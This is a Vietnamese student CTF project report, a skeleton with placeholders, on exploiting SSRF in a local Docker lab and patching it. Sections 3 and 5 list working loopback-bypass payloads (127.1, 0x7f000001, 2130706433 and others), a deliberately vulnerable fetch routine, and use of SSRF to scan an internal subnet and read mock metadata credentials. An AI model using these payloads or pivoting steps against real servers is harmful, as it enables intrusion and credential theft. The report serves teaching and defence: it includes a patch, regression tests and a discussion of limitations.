<!--
  ============================================================================
  BÁO CÁO ĐỒ ÁN THỰC HÀNH CTF — UET.CN3124
  ĐÂY LÀ BẢN NHÁP KHUNG (skeleton). Trước khi nộp, bạn PHẢI:
    1. Điền toàn bộ chỗ đánh dấu [ ... ] (họ tên, MSSV, ngày nộp, hạn nộp).
    2. Chụp screenshot theo danh sách trong docs/evidence/README.md và bỏ vào
       docs/report/evidence/ đúng tên file đã tham chiếu bên dưới.
    3. Viết lại phần "nhận xét của sinh viên" bằng lời của CHÍNH BẠN.
    4. Kiểm tra tổng số trang phần nội dung chính <= 15 (xem bảng ngân sách trang).
  Xuất PDF: xem docs/report/README.md
  ============================================================================
-->

<div class="cover">

# ĐỒ ÁN THỰC HÀNH CTF JEOPARDY

## Khai thác lỗ hổng Server-Side Request Forgery (SSRF) và Pivoting vào mạng nội bộ

<br>

**Học phần:** UET.CN3124 — An toàn và an ninh mạng

**Chủ đề CTF:** Khai thác ứng dụng Web (Web Security) — SSRF

<br>

**Họ và tên sinh viên:** [Họ và tên]

**Mã số sinh viên:** [MSSV]

**Lớp / Khoá:** [Lớp]

<br>

**Ngày nộp:** [dd/mm/yyyy]

**Hạn nộp:** [dd/mm/yyyy]

<br>

*Hà Nội, [tháng/năm]*

</div>

<div class="page-break"></div>

# Trang thông tin

| Mục | Nội dung |
|---|---|
| Học phần | UET.CN3124 — An toàn và an ninh mạng |
| Tên đồ án | Đồ án thực hành CTF Jeopardy — Khai thác lỗ hổng SSRF và Pivoting vào mạng nội bộ |
| Chủ đề CTF | Nhóm 2 — Khai thác ứng dụng Web (Web Security), trọng tâm **SSRF** |
| Hình thức | Bài tập cá nhân (30% điểm tổng kết) |
| Chuẩn đầu ra | CLO4 (60%) — thực thi quy trình an ninh trong môi trường ảo hoá; CLO5 (40%) — lập kế hoạch, phản biện, tự học |
| Họ và tên | [Họ và tên] |
| MSSV | [MSSV] |
| Ngày nộp | [dd/mm/yyyy] |
| Hạn nộp | [dd/mm/yyyy] |

**Bảng ngân sách trang** (tổng phần nội dung chính ≤ 15 trang):

| Mục | Nội dung | Trang dự kiến | Ưu tiên cắt nếu vượt |
|---|---|---|---|
| 1 | Tóm tắt | 0,5 | — |
| 2 | Giới thiệu đề tài và mục tiêu | 1,0 | — |
| 3 | Bối cảnh challenge và kiến thức nền | 2,5 | cắt 3.1 |
| 4 | Môi trường thực nghiệm và công cụ | 1,5 | — |
| 5 | Quy trình thực hiện từng bước | 4,0 | cắt 5.6 |
| 6 | Kết quả thu được | 1,5 | — |
| 7 | Phân tích kỹ thuật và phân tích phòng thủ | 3,0 | — |
| 8 | Phần tùy biến / mở rộng | 1,0 | cắt 8.3 |
| 9 | Đánh giá, hạn chế và bài học | 1,0 | — |
| 10 | Kết luận | 0,5 | — |
| | **Tổng** | **≈ 16,5** | cần tinh chỉnh về ≤ 15 |
| 11 | Tài liệu tham khảo | *không tính* | |
| 12 | Phụ lục | *không tính* | |

<div class="page-break"></div>

# 1. Tóm tắt

Đồ án triển khai một lab SSRF (Server-Side Request Forgery) tự dựng bằng Docker
Compose, mô phỏng mô hình thực tế: một máy chủ nằm trong vùng DMZ (dual-homed)
bị khai thác SSRF để (i) truy cập tài nguyên chỉ dành cho localhost, và (ii) dùng
làm bàn đạp **pivoting** vào một mạng nội bộ bị cô lập hoàn toàn (`internal: true`)
chứa dịch vụ metadata/admin service không có xác thực.

Lab gồm **hai challenge liên hệ chặt chẽ trong cùng một chủ đề** — đúng hình
thức "một cụm nhiệm vụ CTF nhất quán" mà đề bài khuyến nghị:

- **Challenge 1:** bypass blacklist dựa trên so khớp chuỗi (`localhost`,
  `127.0.0.1`, `0.0.0.0`) bằng 6 cách biểu diễn khác nhau của địa chỉ loopback,
  từ đó lấy `FLAG1` từ route `/admin/flag1` vốn chỉ tin tưởng IP nguồn.
- **Challenge 2:** dùng chính endpoint SSRF đó để quét dải `172.21.0.0/24`,
  phát hiện `internal-service` tại `172.21.0.20:8080`, đọc được metadata, đọc
  được "credentials" giả lập (mô phỏng AWS IMDS) và lấy `FLAG2`.

Điểm nhấn của đồ án là phần **phòng thủ có kiểm chứng**: một bản vá
(`app_patched.py`) áp dụng allowlist scheme, resolve DNS và kiểm tra toàn bộ IP
trả về, tắt redirect tự động, giới hạn byte đọc từ socket và ghi log phát hiện.
Một script hồi quy (`test_patch.py`) kiểm 16 payload tấn công (tất cả phải bị
chặn 403) **và** 1 URL công khai hợp lệ (phải vẫn fetch được) để chứng minh bản
vá chặn *đúng mục tiêu* chứ không vô hiệu hoá tính năng. Bộ test còn được chạy
trên bản lỗ hổng như **negative control** để chứng minh nó thực sự phát hiện
được lỗi.

Báo cáo cũng thẳng thắn chỉ ra **hạn chế còn lại của bản vá**: cửa sổ TOCTOU
giữa lúc validate và lúc thư viện HTTP resolve lại DNS vẫn cho phép DNS rebinding
về lý thuyết, và đề xuất hướng khắc phục triệt để (pin IP khi kết nối, hoặc
egress policy ở tầng network).

**Từ khoá:** SSRF, CWE-918, OWASP A10:2021, DNS rebinding, network pivoting,
Docker network segmentation, IMDS, defense-in-depth.

<div class="page-break"></div>

# 2. Giới thiệu đề tài và mục tiêu

## 2.1. Lý do chọn chủ đề

SSRF là lỗ hổng mà **chính máy chủ** thực hiện request thay cho kẻ tấn công. Vì
request xuất phát từ một vị trí mạng tin cậy hơn (máy chủ trong DMZ, có chân
trong mạng nội bộ), ranh giới bảo mật theo mô hình "vành đai" bị vô hiệu hoá hoàn
toàn. Đây là lý do SSRF được xếp vào **OWASP Top 10 (A10:2021)** dù kỹ thuật khai
thác rất đơn giản.

Tôi chọn chủ đề này vì ba lý do:

1. **Đúng phạm vi học phần:** SSRF được nêu đích danh trong nhóm "Khai thác ứng
   dụng Web" của đề bài, nên không phải suy diễn trọng tâm học thuật.
2. **Cho phép tái hiện cục bộ 100%:** toàn bộ lab chạy bằng Docker Compose, không
   phụ thuộc Internet, có thể xoá và dựng lại từ đầu để kiểm chứng (yêu cầu Bước 8
   của đề bài). Điều này quan trọng vì đề bài cho phép giảng viên yêu cầu chạy
   lại script để xác minh tính xác thực.
3. **Có chiều sâu phòng thủ:** SSRF không phải lỗi "vá một dòng là xong". Bản vá
   đúng phải xử lý được root cause, và vẫn còn dư địa để phản biện (DNS
   rebinding, TOCTOU, egress policy). Điều này phù hợp với yêu cầu CLO5 về năng
   lực phản biện của đề bài.

## 2.2. Mục tiêu của đồ án

| # | Mục tiêu | Cách đo lường |
|---|---|---|
| M1 | Dựng được môi trường lab tái hiện được, cô lập, có mô hình mạng 2 lớp | `docker compose up --build -d --wait` → 3 service `(healthy)` |
| M2 | Khai thác thành công Challenge 1, giải thích được **vì sao** blacklist chuỗi thất bại | Lấy được `FLAG1` bằng ≥ 2 payload khác nhau |
| M3 | Khai thác thành công Challenge 2 (pivoting), chứng minh mạng nội bộ bị chạm tới | Lấy được `FLAG2` + metadata + credentials giả lập |
| M4 | Viết bản vá xử lý **root cause**, không phải triệu chứng | Chặn toàn bộ 16 payload tấn công ở tầng validate |
| M5 | Chứng minh bản vá **không chặn oan** URL hợp lệ | `test_patch.py` nhóm D trả về HTTP 200 |
| M6 | Chỉ ra được hạn chế còn lại và hướng khắc phục | Mục 7.5 và 8.2 của báo cáo |

## 2.3. Phạm vi và giới hạn

- **Trong phạm vi:** khai thác SSRF ở tầng ứng dụng (HTTP), pivoting trong mạng
  Docker nội bộ, phòng thủ ở tầng code.
- **Ngoài phạm vi:** tấn công hệ thống thật, kỹ thuật vượt qua egress firewall ở
  tầng hạ tầng, các biến thể SSRF blind/time-based ở quy mô lớn. Mọi hoạt động
  chỉ diễn ra trên lab cục bộ do chính tôi dựng.

# 3. Bối cảnh challenge và kiến thức nền liên quan

## 3.1. SSRF là gì và vì sao nguy hiểm

**Server-Side Request Forgery (SSRF)**, CWE-918 [3], là lớp lỗ hổng xảy ra khi
ứng dụng nhận đầu vào là một URL từ người dùng rồi **tự thực hiện request** tới
URL đó mà không kiểm soát đích đến. Kẻ tấn công không cần quyền truy cập mạng
tới đích; họ "mượn" vị trí mạng của máy chủ.

Cơ chế tấn công tổng quát:

```
Attacker ──(1) gửi URL độc hại──> Ứng dụng (DMZ)
                                        │
                                        └─(2) máy chủ tự gửi request──> Tài nguyên nội bộ
                                                                        (localhost / mạng nội bộ / metadata)
```

Mức độ nguy hiểm đến từ **bất đối xứng về vị trí mạng**: máy chủ thường nằm
trong DMZ và có kết nối tới mạng nội bộ, còn kẻ tấn công thì không. Một tính
năng tưởng như vô hại (preview link, fetch thumbnail, webhook validator, import
ảnh từ URL) biến máy chủ thành một **proxy mù** cho kẻ tấn công.

SSRF nằm trong **OWASP Top 10 — A10:2021** [2]. Trên thực tế, vụ Capital One
năm 2019 [5] là ví dụ kinh điển: một SSRF trên máy chủ WAF đã cho phép đọc
credentials từ AWS Instance Metadata Service (IMDS) và từ đó truy cập dữ liệu
trên S3.

## 3.2. Vì sao "tin theo IP nguồn" (trust-by-source-IP) là sai

Trong lab, route `/admin/flag1` được bảo vệ bằng đoạn mã:

```python
if request.remote_addr not in ("127.0.0.1", "::1"):
    return jsonify({"error": "Forbidden - chỉ truy cập được từ localhost"}), 403
```

Đây là kiểm tra **vị trí mạng**, không phải kiểm tra **danh tính**. Hai điểm sai:

1. **Kiểm tra vị trí không phải xác thực.** Bất kỳ tiến trình nào trên cùng máy
   (kể cả một tiến trình bị lỗi) đều thoả điều kiện này. Khi có SSRF, chính máy
   chủ là người gọi, nên `remote_addr` hiển nhiên bằng `127.0.0.1`.
2. **Nhánh `"::1"` trên thực tế không bao giờ đúng.** Flask dev server chạy
   `app.run(host="0.0.0.0")` nên chỉ mở socket `AF_INET` (IPv4). Tôi đã kiểm
   chứng: request tới `http://[::1]:5000/admin/flag1` trả về lỗi kết nối (xem
   Phụ lục B.3). Đây là ví dụ cho thấy **code bảo vệ có thể trông đúng nhưng
   không hề chạy** — một lý do phải kiểm thử thay vì đọc code.

Bài học: điều kiện duy nhất khiến lỗ hổng SSRF khai thác được là **máy chủ thực
hiện request tới đích do người dùng chỉ định mà không kiểm tra IP đã resolve**.
Mọi thứ khác chỉ là chi tiết triển khai.

## 3.3. Các cách biểu diễn địa chỉ IPv4 mà bộ phân giải chấp nhận

Đây là **cơ sở kỹ thuật của Challenge 1**. Hàm phân giải tên (`getaddrinfo` của
glibc, dùng bên dưới thư viện `requests`/`urllib3`) chấp nhận nhiều định dạng số
kế thừa từ `inet_aton(3)`, không chỉ dạng "bốn octet thập phân":

| Dạng | Ví dụ | Cách hiểu | Resolve thành |
|---|---|---|---|
| Bốn octet | `127.0.0.1` | 8 + 8 + 8 + 8 bit | 127.0.0.1 |
| Rút gọn 2 phần | `127.1` | 8 bit + 24 bit | 127.0.0.1 |
| Số nguyên 32-bit | `2130706433` | `0x7F000001` | 127.0.0.1 |
| Hex một khối | `0x7f000001` | `0x7F000001` | 127.0.0.1 |
| Hex từng octet | `0x7f.0x0.0x0.0x1` | 4 × 8 bit hex | 127.0.0.1 |
| Octal / zero-padding | `0177.0.0.1`, `127.000.000.1` | octet viết theo bát phân | 127.0.0.1 |

Vì tất cả các dạng trên đều **không chứa chuỗi con `127.0.0.1`**, một blacklist
kiểu `if "127.0.0.1" in url` sẽ bỏ lọt toàn bộ. Ngược lại, dạng `http://127.0.0.1.`
(có dấu chấm cuối) **vẫn bị chặn** vì vẫn chứa chuỗi con đó — cho thấy blacklist
vừa bỏ lọt vừa chặn nhầm một cách không nhất quán.

Điểm mấu chốt: blacklist dựa trên **chuỗi** trong khi đích đến thực sự là
**địa chỉ IP sau khi phân giải**. Hai thứ này không tương đương.

## 3.4. Network pivoting và metadata service

**Pivoting** là dùng một máy đã bị chiếm để làm bàn đạp tấn công các máy khác mà
kẻ tấn công không với tới được. Với SSRF, máy chủ DMZ trở thành pivot point.

Trong môi trường cloud, mục tiêu giá trị nhất của pivoting là **Instance Metadata
Service (IMDS)**: một endpoint HTTP chỉ phục vụ nội bộ, địa chỉ link-local
`169.254.169.254`, **không có xác thực** vì nhà cung cấp giả định "chỉ máy trong
mạng nội bộ mới gọi tới được". IMDS trả về thông tin instance và — quan trọng
nhất — **credentials tạm thời của IAM role** gắn với instance.

`internal-service` trong lab mô phỏng chính xác giả định sai này: các endpoint
`/latest/meta-data/`, `/latest/meta-data/iam/security-credentials/` và
`/admin/flag2` **không có bất kỳ lớp xác thực nào**.

Biện pháp của AWS để giảm thiểu chính là **IMDSv2** [6]: yêu cầu `PUT` để lấy
session token, sau đó phải gửi token trong header, kèm giới hạn hop-limit để
request không thể bị chuyển tiếp qua proxy. Đây là ví dụ cho thấy phòng thủ
đúng phải ở tầng giao thức, không chỉ ở tầng ứng dụng.

## 3.5. Kiến thức Docker network liên quan

- **User-defined bridge network** cung cấp DNS nội bộ (embedded DNS `127.0.0.11`),
  nên container gọi nhau được bằng tên service.
- **`internal: true`** xoá default gateway của mạng → container trong mạng đó
  không có route ra Internet. Đây là cách mô phỏng "mạng nội bộ cô lập".
- **Container dual-homed** (có chân ở cả 2 mạng) vừa là thiết kế hợp lý của một
  máy chủ DMZ, vừa **chính là điểm pivot**: nó là cầu nối duy nhất giữa DMZ và
  mạng nội bộ. Bảo mật của toàn hệ thống vì thế phụ thuộc vào việc ứng dụng trên
  cầu nối đó có bị SSRF hay không.
- **`internal: true` không bảo vệ được** trước SSRF: nó chặn kẻ tấn công *bên
  ngoài*, nhưng request do chính container dual-homed phát ra lại hợp lệ về mặt
  mạng. Đây là bài học cốt lõi của Challenge 2.

# 4. Môi trường thực nghiệm và công cụ sử dụng

## 4.1. Kiến trúc lab

![Hình 4.1 — Kiến trúc lab 2 mạng và vị trí điểm pivot](evidence/h4-1-architecture.png)

*Hình 4.1 — Kiến trúc lab: `web-dmz` là container dual-homed duy nhất, đóng vai
trò cầu nối giữa `dmz-net` và `internal-net`.*

| Thành phần | Địa chỉ | Cổng public | Vai trò |
|---|---|---|---|
| `dmz-net` | `172.20.0.0/24` | — | Mạng "Internet-facing", có route ra ngoài |
| `internal-net` | `172.21.0.0/24`, `internal: true` | — | Mạng nội bộ cô lập, **không** có route ra Internet |
| `web-dmz` | `172.20.0.10` + `172.21.0.10` | `5000` | Ứng dụng "URL Preview Service" — **có lỗ hổng SSRF** (`app.py`) |
| `web-dmz-patched` | `172.20.0.11` + `172.21.0.11` | `5001` | Cùng ứng dụng nhưng **đã vá** (`app_patched.py`) — dựng song song để so sánh |
| `internal-service` | `172.21.0.20` | **không map** | Mô phỏng internal admin / cloud metadata service, không có xác thực |

Việc dựng **hai** service web song song (thay vì sửa `CMD` rồi rebuild) là một
quyết định thiết kế nhằm mục tiêu tái hiện: cùng một thời điểm có thể so sánh
hành vi bản lỗ hổng và bản vá với **cùng một bộ payload**, loại bỏ biến số do
môi trường thay đổi giữa hai lần chạy.

## 4.2. Môi trường máy chủ

| Hạng mục | Giá trị |
|---|---|
| Hệ điều hành | Windows 11 (máy cá nhân), shell `bash` (MSYS2) |
| Docker Engine | 29.9.2 (`a82e528`) |
| Docker Compose | v5.6.1 |
| Image nền | `python:3.11-slim` |
| Thư viện ứng dụng | `Flask==3.0.3`, `requests==2.32.3` |
| Công cụ tấn công | script Python tự viết (`exploits/`), `curl` |
| Công cụ quan sát (tuỳ chọn) | Burp Suite Community — dùng qua tham số `--proxy` |
| Công cụ vẽ sơ đồ | draw.io / diagrams.net |

Phiên bản được ghim cụ thể (`Flask==3.0.3`, `requests==2.32.3`) để kết quả tái
hiện được trong tương lai — một yêu cầu ngầm của đề bài khi cho phép giảng viên
chạy lại script để xác minh.

## 4.3. Lý do chọn công cụ

| Công cụ | Lý do chọn | Phương án khác đã cân nhắc |
|---|---|---|
| **Docker Compose** | Dựng được mô hình đa mạng, cô lập mạng (`internal: true`), tái hiện bằng một lệnh, xoá sạch bằng `down` | Máy ảo VirtualBox: nặng hơn, khó snapshot theo từng bước, cấu hình mạng thủ công dễ sai |
| **Flask + `requests`** | Đúng bản chất "ứng dụng web có tính năng fetch URL"; `requests` phản ánh trung thực cách thư viện HTTP phổ biến phân giải hostname | Node.js `axios`: tương đương, nhưng Python thuận tiện cho việc viết script exploit/hồi quy trong cùng ngôn ngữ |
| **Python cho exploit** | Cho phép tham số hoá (subnet, threads, timeout), tái sử dụng logic giữa 3 script, dễ đưa vào CI | curl/bash: nhanh cho PoC đơn lẻ nhưng khó quét dải IP song song và khó kiểm thử hồi quy |
| **`ThreadPoolExecutor`** | Quét 254 host song song, dừng sớm | Quét tuần tự: 254 × 3 s ≈ 12,7 phút, không phù hợp khi demo trước lớp |

Đối chiếu với bảng công cụ gợi ý trong đề bài (mục 5.3) cho nhóm Web Security
(Burp Suite, DevTools, curl, Postman, Docker), đồ án dùng Docker + curl + Burp
(tuỳ chọn) và bổ sung script Python tự viết để tự động hoá & kiểm thử hồi quy.

## 4.4. Cách tái hiện từ môi trường sạch

```bash
# 1. Dựng lab (lần đầu sẽ build image, sau đó dùng cache)
docker compose up --build -d --wait
docker compose ps        # kỳ vọng: 3 service đều (healthy)

# 2. Challenge 1
cd exploits && python3 exploit_ch1_bypass.py --target http://localhost:5000

# 3. Challenge 2
python3 exploit_ch2_scanner.py --target http://localhost:5000 \
    --subnet 172.21.0.0/24 --port 8080 --threads 64

# 4. Kiểm thử bản vá (PASS) và negative control trên bản lỗ hổng (FAIL)
python3 test_patch.py --target http://localhost:5001
python3 test_patch.py --target http://localhost:5000

# 5. Dọn sạch
docker compose down
```

Thời gian dựng lại từ đầu (đã tính cả build image): **≈ 2–3 phút** trên máy thử
nghiệm. Đây là yếu tố đáp ứng yêu cầu Bước 8 của đề bài (chạy lại quy trình từ
đầu để kiểm tra tính lặp lại).

# 5. Quy trình thực hiện từng bước

## 5.1. Bước 1 — Trinh sát: xác định bề mặt tấn công

Ứng dụng `web-dmz` là một "URL Preview Service": người dùng nhập URL, máy chủ
fetch hộ và trả về nội dung. Bề mặt tấn công nằm ở route `/fetch`:

```python
target_url = request.values.get("url", "")          # 1. đầu vào do người dùng kiểm soát

BLACKLIST_KEYWORDS = ["localhost", "127.0.0.1", "0.0.0.0"]
def is_blacklisted(url):
    lowered = url.lower()
    return any(bad in lowered for bad in BLACKLIST_KEYWORDS)   # 2. chặn bằng so khớp CHUỖI

resp = requests.get(target_url, timeout=3)          # 3. máy chủ tự request tới đích
```

Ba quan sát quyết định hướng khai thác:

1. **Đầu vào là URL đầy đủ** → người dùng kiểm soát cả scheme, host và port.
2. **Bộ lọc là blacklist theo chuỗi** → chỉ cần tìm một biểu diễn khác của cùng
   một địa chỉ IP là bỏ lọt (xem mục 3.3).
3. **Có route nội bộ `/admin/flag1` chỉ cho `remote_addr == 127.0.0.1`** → đây là
   đích đến cần "mượn" vị trí mạng của máy chủ để chạm tới.

## 5.2. Bước 2 — Challenge 1: bypass blacklist lấy FLAG1

Giả thuyết: vì bộ lọc so khớp **chuỗi** chứ không kiểm tra **IP sau khi resolve**,
mọi biểu diễn của `127.0.0.1` không chứa đúng chuỗi `127.0.0.1` sẽ đi qua được,
trong khi `getaddrinfo()` vẫn resolve chúng về loopback.

Tôi kiểm chứng giả thuyết này **trước khi** gửi request, bằng cách tách riêng
phần logic blacklist ra chạy thử:

```
--- app.py blacklist check (vulnerable) ---
PASS    http://127.1/admin/flag1
PASS    http://0177.0.0.1/admin/flag1
PASS    http://2130706433/admin/flag1
PASS    http://0x7f000001/admin/flag1
PASS    http://0x7f.0x0.0x0.0x1/admin/flag1
PASS    http://127.000.000.1/admin/flag1
```

Cả 6 payload đều "PASS" bộ lọc. Sau đó chạy PoC thật:

```bash
python3 exploit_ch1_bypass.py --target http://localhost:5000
```

Kết quả (nguyên văn):

```
[*] Target: http://web-dmz:5000
[*] Số payload: 6
[*] Thử lần lượt các payload bypass blacklist...

[-] Payload: http://127.1:5000/admin/flag1
    -> Status: 200, content: {"flag":"FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}"}

============================================================
[+] THÀNH CÔNG với payload: http://127.1:5000/admin/flag1
[+] FLAG1: FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}
============================================================
```

**FLAG1:** `FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}`

![Hình 5.1 — Kết quả khai thác Challenge 1](evidence/h5-1-ch1-flag.png)

*Hình 5.1 — Terminal: payload `http://127.1:5000/admin/flag1` trả về FLAG1.*

## 5.3. Bước 3 — Từ "một payload chạy được" sang "chứng minh nguyên lý"

Một payload thành công chỉ chứng minh blacklist có lỗi. Để chứng minh **nguyên
nhân**, tôi chạy toàn bộ 6 payload và ghi lại mã phản hồi. Kết quả dưới đây lấy
từ lần chạy `test_patch.py` trên **bản lỗ hổng** (mỗi dòng là một payload độc lập):

| # | Payload | HTTP | Nội dung trả về |
|---|---|---|---|
| 1 | `http://127.0.0.1:5000/admin/flag1` | **403** | `URL bị chặn bởi blacklist nội bộ` |
| 2 | `http://127.1:5000/admin/flag1` | **200** | `{"flag":"FLAG{ssrf_blacklist_bypass_via_alt_ip_notation}"}` |
| 3 | `http://0177.0.0.1:5000/admin/flag1` | **200** | (FLAG1) |
| 4 | `http://2130706433:5000/admin/flag1` | **200** | (FLAG1) |
| 5 | `http://0x7f000001:5000/admin/flag1` | **200** | (FLAG1) |
| 6 | `http://0x7f.0x0.0x0.0x1:5000/admin/flag1` | **200** | (FLAG1) |
| 7 | `http://127.000.000.1:5000/admin/flag1` | **200** | (FLAG1) |
| 8 | `http://[::1]:5000/admin/flag1` | **502** | `Max retries exceeded ... host='::1'` |

Bảng này là bằng chứng mạnh nhất cho luận điểm của mục 3.3: **cùng một đích đến**,
chỉ dòng 1 bị chặn (vì chứa đúng chuỗi ký tự), 6 dòng còn lại đều lấy được flag.

Dòng 8 là một phát hiện phụ quan trọng: payload IPv6 **không hoạt động** trong lab
này. Ban đầu tôi đưa `[::1]` vào danh sách payload vì đó là biểu diễn loopback
hợp lệ; nhưng kết quả 502 cho thấy Flask dev server bind `0.0.0.0` chỉ mở socket
IPv4. Tôi đã **loại payload này khỏi danh sách exploit** và ghi lại lý do trong
code, thay vì để script báo "FAIL" gây hiểu nhầm. Đây là ví dụ cụ thể cho việc
phải kiểm chứng giả thuyết thay vì tin vào lý thuyết.

## 5.4. Bước 4 — Challenge 2: dùng SSRF làm bàn đạp quét mạng nội bộ

Giả thuyết: vì `web-dmz` có chân ở `internal-net`, mọi request do nó phát ra
**hợp lệ về mặt mạng**, kể cả khi đích là IP nội bộ. Do đó có thể "mượn" nó làm
scanner.

Khó khăn đầu tiên là hiệu năng. Script ban đầu quét tuần tự:

```python
for ip in network.hosts():              # 254 host
    probe_host(base, str(ip), port)     # mỗi host timeout 3 s
```

Với 254 host, trường hợp xấu nhất là **254 × 3 s ≈ 12,7 phút**. Tôi chuyển sang
`ThreadPoolExecutor` với 64 luồng. Nhưng phiên bản thứ hai vẫn quét hết 254 host
dù đã tìm thấy service ở host thứ 2 — nguyên nhân là **submit tất cả future cùng
lúc**: các future chưa kịp chạy vẫn nằm trong hàng đợi và `cancel()` không huỷ
được future đang chờ. Giải pháp là **gửi theo từng lô** đúng bằng số luồng và
dừng ngay khi lô hiện tại có kết quả.

Kết quả sau khi sửa:

```bash
python3 exploit_ch2_scanner.py --target http://localhost:5000 \
    --subnet 172.21.0.0/24 --port 8080 --threads 64
```

```
[*] Target SSRF entrypoint: http://web-dmz:5000
[*] Dải nội bộ cần quét: 172.21.0.0/24, port 8080
[*] Quét 254 host với 64 luồng, timeout 3.0s/host
[*] (quét tuần tự sẽ mất ~12.7 phút, đa luồng chỉ vài giây)

[*] Dừng sớm: chỉ cần quét 4/254 host để tìm ra service.
[+] Phát hiện internal-service tại 172.21.0.20:8080
```

> **Lưu ý về con số `n/254`:** giá trị `n` **không tất định** giữa các lần chạy —
> nó phụ thuộc thứ tự các future hoàn thành trong lô đầu tiên (64 host). Các lần
> chạy thực tế đã quan sát được `n ∈ {1, 4}`. Điều quan trọng không phải con số
> tuyệt đối, mà là **`n` luôn nhỏ hơn hẳn 254** nhờ cơ chế dừng sớm. Bản in ra
> tiến độ `n/254` chính là công cụ để phát hiện lỗi "đa luồng nhưng không dừng
> sớm" đã mô tả ở mục 5.7.

Cần nhấn mạnh: việc tìm ra `172.21.0.20` nhanh không phải may mắn về thứ tự IP
(host `.20` nằm trong lô đầu tiên gồm 64 host), và **toàn bộ** traffic quét đều
đi qua endpoint `/fetch` của `web-dmz` — máy attacker không hề có route tới
`172.21.0.0/24`. Đây chính là định nghĩa của pivoting.

## 5.5. Bước 5 — Khai thác metadata và credentials giả lập

Sau khi xác định được service, tôi khai thác toàn bộ các endpoint **không có xác
thực** của nó (nguyên văn output):

```
[*] GET /latest/meta-data/ -> ["iam/","hostname","instance-id"]

[*] GET /latest/meta-data/iam/security-credentials/ -> {"AccessKeyId":"FAKE-DEMO-ACCESS-KEY","SecretAccessKey":"FAKE-DEMO-SECRET-KEY","Token":"FAKE-DEMO-SESSION-TOKEN"}

============================================================
[+] FLAG2: FLAG{ssrf_pivoting_reached_internal_metadata_service}
============================================================
```

**FLAG2:** `FLAG{ssrf_pivoting_reached_internal_metadata_service}`

![Hình 5.2 — Kết quả pivoting: metadata, credentials và FLAG2](evidence/h5-2-ch2-metadata.png)

*Hình 5.2 — Terminal: đến được metadata service, đọc được credentials giả lập và FLAG2.*

Điểm quan trọng về mặt học thuật: **FLAG2 chỉ là hệ quả**, còn thứ thực sự nguy
hiểm là 2 dòng phía trên. Trong một môi trường cloud thật, hai dòng đó tương
đương việc lộ `AccessKeyId` / `SecretAccessKey` / session token của IAM role gắn
với instance — đủ để kẻ tấn công thao tác trên toàn bộ tài nguyên mà role đó có
quyền, không cần exploit thêm bất kỳ lỗ hổng nào.

Với bản vá, cùng script này sẽ dừng ngay ở bước quét và báo không tìm thấy service:

```
[!] Không tìm thấy internal-service trong dải IP đã quét.
```

## 5.6. Bước 6 — Viết bản vá và kiểm thử hồi quy

Nguyên tắc: **vá root cause, không vá triệu chứng**. Triệu chứng là "có người lấy
được flag"; root cause là "/fetch cho phép request tới IP nội bộ sau khi đã
resolve". Ánh xạ lỗ hổng → biện pháp:

| Lỗ hổng | Bản chất | Biện pháp trong `app_patched.py` |
|---|---|---|
| #1 Blacklist theo chuỗi | Kiểm tra *chuỗi* thay vì *IP sau resolve* | **Allowlist** scheme `{http, https}` + **resolve toàn bộ IP** rồi kiểm tra từng IP |
| #2 Không kiểm tra IP đích, tự động follow redirect | Redirect có thể trỏ về IP nội bộ **sau** khi đã qua bước kiểm tra | `allow_redirects=False` + từ chối nếu `resp.is_redirect`; chặn thêm credential nhúng và giới hạn byte đọc |
| #3 Trust-by-source-IP ở `/admin/flag1` | Kiểm tra vị trí mạng, không phải danh tính | **Cố ý giữ nguyên** để chứng minh: chỉ cần vá `/fetch` là đã vô hiệu hoá khai thác. Khuyến nghị thực tế: dùng token/session thay vì IP |

Đoạn mã cốt lõi:

```python
def is_safe_ip(ip_str: str) -> bool:
    ip = ipaddress.ip_address(ip_str)
    return not (ip.is_private or ip.is_loopback or ip.is_link_local
                or ip.is_multicast or ip.is_reserved or ip.is_unspecified)

def validate_url(url: str):
    parsed = urlparse(url)
    if parsed.scheme not in ALLOWED_SCHEMES:            # allowlist scheme
        return False, f"Scheme '{parsed.scheme}' không được phép"
    hostname = parsed.hostname
    if parsed.username or parsed.password:              # chặn user:pass@host
        return False, "URL chứa thông tin đăng nhập nhúng"
    for ip in resolve_all_ips(hostname):                # kiểm tra MỌI IP
        if not is_safe_ip(ip):
            return False, f"IP đích '{ip}' nằm trong dải bị chặn"
    return True, "OK"
```

Tôi kiểm chứng bằng `ipaddress` trước khi tích hợp, để chắc chắn không có dải nào
bị bỏ sót:

```
127.0.0.1        private=True  loopback=True  linklocal=False -> BLOCKED
172.21.0.20      private=True  loopback=False linklocal=False -> BLOCKED
::1              private=True  loopback=True  linklocal=False -> BLOCKED
169.254.169.254  private=True  loopback=False linklocal=True  -> BLOCKED
::ffff:127.0.0.1 private=True  loopback=True  linklocal=False -> BLOCKED
0.0.0.0          private=True  loopback=False linklocal=False -> BLOCKED
8.8.8.8          private=False loopback=False linklocal=False -> ALLOWED
```

Đáng chú ý: `::ffff:127.0.0.1` (IPv4-mapped IPv6) cũng bị chặn — nếu chỉ kiểm tra
`is_loopback` thì trường hợp này sẽ **lọt**, vì về mặt biểu diễn nó không thuộc
mạng `::1/128`.

Song song, `test_patch.py` kiểm 4 nhóm, trong đó **nhóm D là test false-positive**
— điều mà bản kiểm thử đầu tiên của tôi thiếu:

| Nhóm | Số case | Kỳ vọng |
|---|---|---|
| A — bypass loopback (CH1) | 8 | 403 |
| B — private / link-local (CH2, gồm `169.254.169.254`) | 5 | 403 |
| C — scheme bị cấm + credential nhúng | 3 | 403 |
| D — **URL công khai hợp lệ** | 1 | **HTTP 200 (không bị chặn)** |

## 5.7. Khó khăn gặp phải và cách xử lý

| # | Vấn đề | Dấu hiệu nhận biết | Cách xử lý |
|---|---|---|---|
| 1 | Payload IPv6 `[::1]` không chạy | HTTP 502 `Max retries exceeded ... host='::1'` | Đọc lại `app.run(host="0.0.0.0")` → chỉ `AF_INET`. Loại payload, ghi chú lý do trong code thay vì để báo FAIL sai |
| 2 | Quét dải nội bộ quá chậm | 254 host × 3 s ≈ 12,7 phút | Chuyển sang `ThreadPoolExecutor` 64 luồng |
| 3 | Đa luồng nhưng **vẫn không dừng sớm** | Progress chạy tới `254/254` dù đã thấy service | Nhận ra `submit()` tất cả future khiến `cancel()` vô hiệu; sửa thành gửi theo lô |
